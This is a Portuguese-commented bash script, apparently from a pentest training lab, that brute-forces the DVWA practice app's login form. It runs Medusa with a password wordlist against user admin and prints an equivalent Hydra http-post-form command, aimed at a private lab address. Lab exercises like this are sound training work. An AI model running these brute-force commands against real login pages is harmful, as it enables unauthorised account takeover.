#!/usr/bin/env bash
#
# 02-brute-dvwa.sh — Ataque ao formulario de login do DVWA (HTTP POST)
# Uso: ./02-brute-dvwa.sh <IP_DO_ALVO>
#
# Pre-requisito: DVWA em Security Level = low.
# Dica: confirme os nomes dos campos e a msg de erro com as DevTools (aba Network)
#       ou com o Burp Suite antes de rodar.
#
set -euo pipefail

ALVO="${1:-192.168.56.102}"
SENHAS="wordlists/senhas-comuns.txt"

echo "=========================================================="
echo " OPCAO A — Medusa (modulo http)"
echo "=========================================================="
medusa -h "$ALVO" \
       -u admin \
       -P "$SENHAS" \
       -M http \
       -m DIR:/dvwa/login.php \
       -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
       -m FORM-DATA:"post" \
       -m DENY-SIGNAL:"Login failed" \
       -t 2 -f -v 4 || true

echo
echo "=========================================================="
echo " OPCAO B — Hydra (geralmente mais simples p/ formularios web)"
echo "=========================================================="
echo "Comando equivalente com Hydra:"
cat <<'EOF'
hydra -l admin -P wordlists/senhas-comuns.txt \
      192.168.56.102 http-post-form \
      "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
EOF

echo
echo "[+] Validar manualmente logando no navegador: http://$ALVO/dvwa/"
